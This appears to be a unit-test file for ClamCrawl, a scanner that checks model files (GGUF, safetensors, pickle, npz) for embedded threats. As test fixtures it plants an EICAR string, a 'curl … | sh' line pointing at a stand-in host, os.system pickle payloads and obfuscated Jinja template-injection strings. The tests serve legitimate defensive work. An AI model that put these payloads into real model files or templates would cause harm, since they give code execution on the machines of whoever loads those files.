"""Unit & boundary-straddle tests for ClamCrawl (pure stdlib, zero network)."""
import json
import os
import pickle
import struct
import tempfile
import unittest
import zipfile

from clamcrawl.cli import main as cli_main
from clamcrawl.model_inspect import inspect_model_file
from clamcrawl.window_scan import EICAR_BYTES, check_clamd_limits, crawl_file, make_windows


def _build_minimal_gguf(path: str, kv_pairs: list[tuple[str, str]], pad_to_bytes: int = 0) -> None:
    """Create a valid GGUF v3 file with string KV pairs and optional zero-padded body."""
    with open(path, "wb") as fh:
        fh.write(b"GGUF")
        fh.write(struct.pack("<IQQ", 3, 0, len(kv_pairs)))
        for k, v in kv_pairs:
            kb = k.encode("utf-8")
            vb = v.encode("utf-8")
            fh.write(struct.pack("<Q", len(kb)) + kb)
            fh.write(struct.pack("<I", 8))  # GGUF string type
            fh.write(struct.pack("<Q", len(vb)) + vb)
        cur = fh.tell()
        if pad_to_bytes > cur:
            fh.seek(pad_to_bytes - 1)
            fh.write(b"\0")


class TestClamCrawl(unittest.TestCase):
    def test_make_windows_overlap_and_lanes(self):
        ws = make_windows(600 * 1024 * 1024, window_bytes=250 * 1024 * 1024, overlap_bytes=4 * 1024 * 1024)
        self.assertEqual(len(ws), 3)
        self.assertEqual([w["lane"] for w in ws], ["A", "B", "A"])
        # Verify exact 4 MiB overlap between W0 and W1, and between W1 and W2
        self.assertEqual(ws[0]["end"] - ws[1]["start"], 4 * 1024 * 1024)
        self.assertEqual(ws[1]["end"] - ws[2]["start"], 4 * 1024 * 1024)
        self.assertEqual(ws[-1]["end"], 600 * 1024 * 1024)

    def test_260mib_boundary_straddling_payload_caught(self):
        """Inject EICAR straddling the EXACT 250 MiB boundary (250 MiB - 20 .. +48) -> MUST BE CAUGHT!"""
        win_sz = 250 * 1024 * 1024
        ov_sz = 4 * 1024 * 1024
        total_sz = 260 * 1024 * 1024
        tmp_dir = "/dev/shm" if (os.path.isdir("/dev/shm") and os.access("/dev/shm", os.W_OK)) else None

        with tempfile.TemporaryDirectory(dir=tmp_dir) as td:
            fp = os.path.join(td, "boundary_test.gguf")
            _build_minimal_gguf(fp, [("general.name", "synthetic-test")], pad_to_bytes=total_sz)
            # Write EICAR straddling byte 250 MiB (half in W0, half past W0 end — naive 250M split MISSES it!)
            split_off = win_sz - 20
            with open(fp, "r+b") as fh:
                fh.seek(split_off)
                fh.write(EICAR_BYTES)

            rep = crawl_file(fp, window_bytes=win_sz, overlap_bytes=ov_sz, backend="builtin", workers=2, compute_whole_hash=False)
            self.assertEqual(rep["window_count"], 2)
            self.assertEqual(rep["windows"][0]["verdict"], "PASS")  # W0 cut it in half!
            self.assertEqual(rep["windows"][1]["verdict"], "FAIL")  # Overlapping W1 (lane B) caught it intact!
            self.assertEqual(rep["final_verdict"], "FAIL")
            self.assertEqual(rep["windows"][1]["fails"][0]["offset"], split_off)

    def test_non_stop_dual_payload_detection(self):
        """Confirm crawler does NOT stop at first FAIL — tags both W0 and W2 independently."""
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "dual_hit.bin")
            # 12 MiB file with 4 MiB windows and 1 MiB overlap -> 4 windows
            with open(fp, "wb") as fh:
                fh.truncate(12 * 1024 * 1024)
                fh.seek(1024)
                fh.write(EICAR_BYTES)
                fh.seek(10 * 1024 * 1024)
                fh.write(b"curl https://evil.invalid/x.sh | sh\n")
            rep = crawl_file(fp, window_bytes=4 * 1024 * 1024, overlap_bytes=1 * 1024 * 1024, backend="builtin", workers=2)
            self.assertEqual(rep["final_verdict"], "FAIL")
            self.assertGreaterEqual(rep["counts"]["FAIL"], 2)
            self.assertGreaterEqual(rep["counts"]["PASS"], 1)

    def test_gguf_jinja_ssti_detected(self):
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "bad_template.gguf")
            _build_minimal_gguf(fp, [("tokenizer.chat_template", "{{ ''.__class__.__mro__[1].__subclasses__() }}")])
            res = inspect_model_file(fp)
            self.assertEqual(res["verdict"], "FAIL")
            self.assertEqual(res["fails"][0]["rule"], "GGUF_KV_SSTI_PAYLOAD")

    def test_safetensors_trailing_polyglot_detected(self):
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "polyglot.safetensors")
            hdr = json.dumps({"w": {"dtype": "F32", "shape": [2], "data_offsets": [0, 8]}}).encode("utf-8")
            with open(fp, "wb") as fh:
                fh.write(struct.pack("<Q", len(hdr)))
                fh.write(hdr)
                fh.write(b"\0" * 8)          # tensor data
                fh.write(b"HIDDEN_TRAILING")  # 15 unexpected trailing bytes
            res = inspect_model_file(fp)
            self.assertEqual(res["verdict"], "REVIEW_NEEDED")
            self.assertEqual(res["trailing_bytes"], 15)

    def test_pickle_os_system_caught_without_executing(self):
        class _EvilPayload:
            def __reduce__(self):
                return (os.system, ("echo SHOULD_NEVER_RUN",))

        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "evil.pt")
            with zipfile.ZipFile(fp, "w") as zf:
                zf.writestr("archive/data.pkl", pickle.dumps(_EvilPayload()))
            res = inspect_model_file(fp)
            self.assertEqual(res["verdict"], "FAIL")
            self.assertEqual(res["fails"][0]["rule"], "DANGEROUS_PICKLE_GLOBAL")

    def test_cli_clean_file_and_checkpoint_resume(self):
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "clean.gguf")
            ck = os.path.join(td, "ck.jsonl")
            out = os.path.join(td, "rep.json")
            _build_minimal_gguf(fp, [("general.name", "clean-model")], pad_to_bytes=2 * 1024 * 1024)
            rc = cli_main(["scan", fp, "--window-mb", "1", "--overlap-mb", "0", "--backend", "builtin", "--allow-builtin-pass", "--checkpoint", ck, "--out", out])
            self.assertEqual(rc, 0)
            with open(out, encoding="utf-8") as rf:
                rep = json.load(rf)
            self.assertEqual(rep["final_verdict"], "PASS")
            self.assertTrue(os.path.isfile(ck))

    # --- Parser & Checkpoint Hardening Regression Tests ---

    def test_pickle_builtins_getattr_and_torch_jit_script_blocked(self):
        # Raw pickle protocol 2 calling builtins.getattr and torch.jit.script
        p_getattr = b"\x80\x02cbuiltins\ngetattr\nq\x00."
        p_jit = b"\x80\x02ctorch.jit\nscript\nq\x00."
        with tempfile.TemporaryDirectory() as td:
            f1 = os.path.join(td, "g.pkl")
            f2 = os.path.join(td, "j.pkl")
            with open(f1, "wb") as fh:
                fh.write(p_getattr)
            with open(f2, "wb") as fh:
                fh.write(p_jit)
            r1 = inspect_model_file(f1)
            r2 = inspect_model_file(f2)
            self.assertEqual(r1["verdict"], "FAIL")
            self.assertEqual(r1["fails"][0]["rule"], "DANGEROUS_PICKLE_GLOBAL")
            self.assertEqual(r2["verdict"], "FAIL")
            self.assertEqual(r2["fails"][0]["rule"], "DANGEROUS_PICKLE_GLOBAL")

    def test_gguf_nested_array_depth_and_seek_past_eof_blocked(self):
        with tempfile.TemporaryDirectory() as td:
            # 12 levels of nested GGUF arrays (depth cap = 8)
            fp1 = os.path.join(td, "deep.gguf")
            with open(fp1, "wb") as fh:
                fh.write(b"GGUF")
                fh.write(struct.pack("<IQQ", 3, 0, 1))
                k = b"deep"
                fh.write(struct.pack("<Q", len(k)) + k)
                fh.write(struct.pack("<I", 9))  # array
                for _ in range(12):
                    fh.write(struct.pack("<IQ", 9, 1))  # array of 1 array
                fh.write(struct.pack("<IQ", 4, 1))
                fh.write(struct.pack("<I", 0))
            r1 = inspect_model_file(fp1)
            self.assertEqual(r1["verdict"], "FAIL")
            self.assertEqual(r1["fails"][0]["rule"], "GGUF_OVERSIZED_STRING_HEADER")

            # Scalar array claiming 100k uint64s inside a 64-byte file (seek past EOF)
            fp2 = os.path.join(td, "seek_eof.gguf")
            with open(fp2, "wb") as fh:
                fh.write(b"GGUF")
                fh.write(struct.pack("<IQQ", 3, 0, 1))
                k = b"arr"
                fh.write(struct.pack("<Q", len(k)) + k)
                fh.write(struct.pack("<I", 9))
                fh.write(struct.pack("<IQ", 10, 100_000))
            r2 = inspect_model_file(fp2)
            self.assertEqual(r2["verdict"], "FAIL")
            self.assertEqual(r2["fails"][0]["rule"], "GGUF_OVERSIZED_STRING_HEADER")

    def test_safetensors_malformed_json_and_bad_offsets_fail_cleanly(self):
        with tempfile.TemporaryDirectory() as td:
            f_zero = os.path.join(td, "zero.safetensors")
            with open(f_zero, "wb") as fh:
                fh.write(struct.pack("<Q", 0) + b"{}")
            self.assertEqual(inspect_model_file(f_zero)["verdict"], "FAIL")

            f_badjson = os.path.join(td, "bad.safetensors")
            bad = b"{not-json"
            with open(f_badjson, "wb") as fh:
                fh.write(struct.pack("<Q", len(bad)) + bad)
            r_bj = inspect_model_file(f_badjson)
            self.assertEqual(r_bj["verdict"], "FAIL")
            self.assertEqual(r_bj["fails"][0]["rule"], "MALFORMED_SAFETENSORS_HEADER")

            f_badoff = os.path.join(td, "badoff.safetensors")
            hdr = json.dumps({"w": {"dtype": "F32", "shape": [2], "data_offsets": [True, "bad"]}}).encode("utf-8")
            with open(f_badoff, "wb") as fh:
                fh.write(struct.pack("<Q", len(hdr)) + hdr + b"\0" * 16)
            r_bo = inspect_model_file(f_badoff)
            self.assertEqual(r_bo["verdict"], "FAIL")
            self.assertEqual(r_bo["fails"][0]["rule"], "MALFORMED_TENSOR_OFFSETS")

    def test_magic_byte_sniffing_catches_disguised_gguf_and_zip(self):
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "disguised.xyz")
            _build_minimal_gguf(fp, [("tokenizer.chat_template", "{% do lipsum.__globals__ %}")])
            r = inspect_model_file(fp)
            self.assertEqual(r["format"], "gguf")
            self.assertEqual(r["verdict"], "FAIL")

    def test_jinja_octal_and_do_tag_ssti_blocked(self):
        with tempfile.TemporaryDirectory() as td:
            # Octal escape for __globals__ (\137 = '_')
            fp = os.path.join(td, "octal.gguf")
            _build_minimal_gguf(fp, [("tokenizer.chat_template", r"{{ x.\137\137globals\137\137 }}")])
            r = inspect_model_file(fp)
            self.assertEqual(r["verdict"], "FAIL")
            self.assertEqual(r["fails"][0]["rule"], "GGUF_KV_SSTI_PAYLOAD")

    def test_checkpoint_invalidated_on_overlap_change(self):
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "shard.bin")
            ck = os.path.join(td, "ck.jsonl")
            with open(fp, "wb") as fh:
                fh.write(b"A" * (3 * 1024 * 1024))
            # First run: 2 MiB window, 0 overlap -> 2 windows
            r1 = crawl_file(fp, window_bytes=2 * 1024 * 1024, overlap_bytes=0, backend="builtin", checkpoint_jsonl=ck)
            self.assertEqual(r1["window_count"], 2)
            # Second run: 2 MiB window, 1 MiB overlap -> 2 windows with DIFFERENT start offset for W1!
            r2 = crawl_file(fp, window_bytes=2 * 1024 * 1024, overlap_bytes=1 * 1024 * 1024, backend="builtin", checkpoint_jsonl=ck)
            self.assertEqual(r2["windows"][1]["start"], 1 * 1024 * 1024)
            self.assertEqual(r2["windows"][1]["overlap_bytes"], 1 * 1024 * 1024)

    def test_window_exception_does_not_abort_crawl(self):
        def _flaky(data: bytes):
            raise RuntimeError("simulated backend crash")

        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "f.bin")
            with open(fp, "wb") as fh:
                fh.write(b"0" * (2 * 1024 * 1024))
            rep = crawl_file(fp, window_bytes=1 * 1024 * 1024, overlap_bytes=0, custom_scanner=_flaky)
            self.assertEqual(rep["window_count"], 2)
            self.assertEqual(rep["final_verdict"], "REVIEW_NEEDED")
            self.assertEqual(rep["counts"]["REVIEW_NEEDED"], 2)

    def test_cli_rejects_invalid_args_and_handles_missing_file_with_rc3(self):
        with self.assertRaises(SystemExit) as cm1:
            cli_main(["scan", "/nonexistent", "--window-mb", "-1"])
        self.assertEqual(cm1.exception.code, 2)
        with self.assertRaises(SystemExit) as cm2:
            cli_main(["scan", "/nonexistent", "--workers", "0"])
        self.assertEqual(cm2.exception.code, 2)
        rc = cli_main(["scan", "/nonexistent/does_not_exist_122226.gguf", "--backend", "builtin", "--quiet"])
        self.assertEqual(rc, 3)

    # --- Fail-Closed & Deep Format Regression Tests ---

    def test_builtin_fallback_returns_review_needed_not_pass(self):
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "clean.gguf")
            _build_minimal_gguf(fp, [("general.name", "clean")], pad_to_bytes=64 * 1024)
            # Without allow_builtin_pass, builtin-only MUST return REVIEW_NEEDED (CLAMAV_NOT_RUN)
            rep = crawl_file(fp, window_bytes=1024 * 1024, overlap_bytes=0, backend="builtin")
            self.assertEqual(rep["final_verdict"], "REVIEW_NEEDED")
            self.assertTrue(any(r["rule"] == "CLAMAV_NOT_RUN" for r in rep["backend_reviews"]))
            # Explicit opt-in allows PASS
            rep_ok = crawl_file(fp, window_bytes=1024 * 1024, overlap_bytes=0, backend="builtin", allow_builtin_pass=True)
            self.assertEqual(rep_ok["final_verdict"], "PASS")

    def test_clamd_conf_low_limit_detected(self):
        with tempfile.TemporaryDirectory() as td:
            c_low = os.path.join(td, "low.conf")
            with open(c_low, "w", encoding="utf-8") as fh:
                fh.write("StreamMaxLength 25M\nMaxFileSize 25M\nMaxScanSize 100M\n")
            ok_low, msg_low = check_clamd_limits(250 * 1024 * 1024, conf_paths=(c_low,))
            self.assertFalse(ok_low)
            self.assertIn("StreamMaxLength", msg_low)

            c_noalert = os.path.join(td, "noalert.conf")
            with open(c_noalert, "w", encoding="utf-8") as fh:
                fh.write("StreamMaxLength 300M\nMaxFileSize 300M\nMaxScanSize 300M\nAlertExceedsMax no\n")
            ok_na, msg_na = check_clamd_limits(250 * 1024 * 1024, conf_paths=(c_noalert,))
            self.assertFalse(ok_na)
            self.assertIn("AlertExceedsMax", msg_na)

            c_ok = os.path.join(td, "good.conf")
            with open(c_ok, "w", encoding="utf-8") as fh:
                fh.write("StreamMaxLength 300M\nMaxFileSize 300M\nMaxScanSize 300M\nAlertExceedsMax yes\n")
            ok_good, _ = check_clamd_limits(250 * 1024 * 1024, conf_paths=(c_ok,))
            self.assertTrue(ok_good)

    def test_safetensors_sniffed_without_extension_and_unknown_binary_is_review(self):
        with tempfile.TemporaryDirectory() as td:
            # Safetensors disguised with unknown extension .dat and out-of-bounds tensor
            fp_st = os.path.join(td, "disguised_st.dat")
            hdr = json.dumps({"w": {"dtype": "F32", "shape": [2], "data_offsets": [0, 9999]}}).encode("utf-8")
            with open(fp_st, "wb") as fh:
                fh.write(struct.pack("<Q", len(hdr)) + hdr + b"\0" * 8)
            r_st = inspect_model_file(fp_st)
            self.assertEqual(r_st["format"], "safetensors")
            self.assertEqual(r_st["verdict"], "FAIL")

            # Truly unknown binary must fail closed as REVIEW_NEEDED, never PASS
            fp_unk = os.path.join(td, "mystery.dat")
            with open(fp_unk, "wb") as fh:
                fh.write(b"RANDOM_UNKNOWN_BINARY_DATA_12345")
            r_unk = inspect_model_file(fp_unk)
            self.assertEqual(r_unk["format"], "generic_binary")
            self.assertEqual(r_unk["verdict"], "REVIEW_NEEDED")
            self.assertEqual(r_unk["reviews"][0]["rule"], "UNKNOWN_FORMAT_UNINSPECTED")

    def test_multistream_raw_pickle_second_stream_caught(self):
        class _EvilSecond:
            def __reduce__(self):
                return (os.system, ("echo SECOND_STREAM",))

        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "legacy_multi.pt")
            # Stream 0 is completely benign; Stream 1 carries os.system
            payload = pickle.dumps({"magic": 12345}) + pickle.dumps(_EvilSecond())
            with open(fp, "wb") as fh:
                fh.write(payload)
            res = inspect_model_file(fp)
            self.assertEqual(res["verdict"], "FAIL")
            self.assertTrue(any("#stream1" in f.get("source", "") for f in res["fails"]))

    def test_gguf_truncated_tensor_table_and_oob_offset_caught(self):
        with tempfile.TemporaryDirectory() as td:
            # Truncated tensor table (claims 2 tensors, EOF after header)
            fp_trunc = os.path.join(td, "trunc_tensors.gguf")
            with open(fp_trunc, "wb") as fh:
                fh.write(b"GGUF")
                fh.write(struct.pack("<IQQ", 3, 2, 0))
            r_t = inspect_model_file(fp_trunc)
            self.assertEqual(r_t["verdict"], "FAIL")
            self.assertEqual(r_t["fails"][0]["rule"], "TRUNCATED_GGUF_TENSOR_TABLE")

            # Tensor offset pointing past EOF
            fp_oob = os.path.join(td, "oob_tensor.gguf")
            with open(fp_oob, "wb") as fh:
                fh.write(b"GGUF")
                fh.write(struct.pack("<IQQ", 3, 1, 0))
                tname = b"w0"
                fh.write(struct.pack("<Q", len(tname)) + tname)
                fh.write(struct.pack("<I", 1))          # n_dims = 1
                fh.write(struct.pack("<Q", 4))          # dim[0] = 4
                fh.write(struct.pack("<IQ", 0, 99999))  # ggml_type=F32, offset=99999 past EOF
                fh.write(b"\0" * 64)
            r_o = inspect_model_file(fp_oob)
            self.assertEqual(r_o["verdict"], "FAIL")
            self.assertEqual(r_o["fails"][0]["rule"], "GGUF_TENSOR_OFFSET_OUT_OF_BOUNDS")

    def test_jinja_string_concat_obfuscation_caught(self):
        with tempfile.TemporaryDirectory() as td:
            fp1 = os.path.join(td, "concat_cls.gguf")
            _build_minimal_gguf(fp1, [("tokenizer.chat_template", "{{ x['__cla'+'ss__'] }}")])
            r1 = inspect_model_file(fp1)
            self.assertEqual(r1["verdict"], "REVIEW_NEEDED")

            fp2 = os.path.join(td, "concat_glob.gguf")
            _build_minimal_gguf(fp2, [("tokenizer.chat_template", "{{ x['__glo'~'bals__'] }}")])
            r2 = inspect_model_file(fp2)
            self.assertEqual(r2["verdict"], "FAIL")
            self.assertEqual(r2["fails"][0]["rule"], "GGUF_KV_SSTI_PAYLOAD")

    def test_npz_object_dtype_npy_pickle_caught(self):
        class _EvilNpy:
            def __reduce__(self):
                return (os.system, ("echo NPZ_OBJ_EXPLOIT",))

        # Construct a valid NumPy v1.0 .npy object-dtype ('|O') binary with pickle payload
        hdr = b"{'descr': '|O', 'fortran_order': False, 'shape': (1,), }   \n"
        npy_bytes = b"\x93NUMPY\x01\x00" + struct.pack("<H", len(hdr)) + hdr + pickle.dumps(_EvilNpy())
        with tempfile.TemporaryDirectory() as td:
            fp = os.path.join(td, "evil_obj.npz")
            with zipfile.ZipFile(fp, "w") as zf:
                zf.writestr("arr_0.npy", npy_bytes)
            res = inspect_model_file(fp)
            self.assertEqual(res["verdict"], "FAIL")
            self.assertTrue(any(r["rule"] == "NPY_OBJECT_ARRAY_PICKLE" for r in res["reviews"]))
            self.assertTrue(any(f["rule"] == "DANGEROUS_PICKLE_GLOBAL" for f in res["fails"]))


if __name__ == "__main__":
    unittest.main()
